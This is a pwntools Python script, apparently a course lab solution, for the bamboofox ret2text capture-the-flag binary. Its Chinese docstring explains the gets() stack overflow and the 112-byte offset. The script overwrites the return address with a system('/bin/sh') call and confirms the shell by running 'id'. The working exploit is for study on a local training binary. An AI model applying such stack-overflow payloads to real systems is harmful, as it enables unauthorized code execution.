#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-1 ret2text（bamboofox）
思路：程序仅开 NX、无 PIE/Canary。main 中 gets(buf) 存在栈溢出，
     secure() 内 0x804863a 处直接以 "/bin/sh" 为参数调用 system@plt，
     将 main 返回地址覆盖为该地址即可拿到 shell。
偏移：buf 位于 ebp-0x6c，覆盖到返回地址共 0x6c+4 = 112 字节。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './ret2text'
io = process(BIN)

# 动态确认偏移：cyclic 定位（报告用），此处直接用静态分析结果 112
offset = 112
ret2win = 0x804863a          # mov DWORD PTR [esp],0x8048763("/bin/sh"); call system@plt

io.recvuntil(b'anything?\n')
payload = b'A' * offset + p32(ret2win)
io.sendline(payload)

# 验证 shell
io.sendline(b'echo RET2TEXT_PWNED; id')
_out = io.recvuntil(b'groups', timeout=5)
try:
    _out += io.recv(timeout=0.5)
except Exception:
    pass
import sys as _s; _s.stdout.write(_out.decode('utf-8','replace')); _s.stdout.flush()
log.success('ret2text: shell obtained!')
io.sendline(b'exit')
io.wait()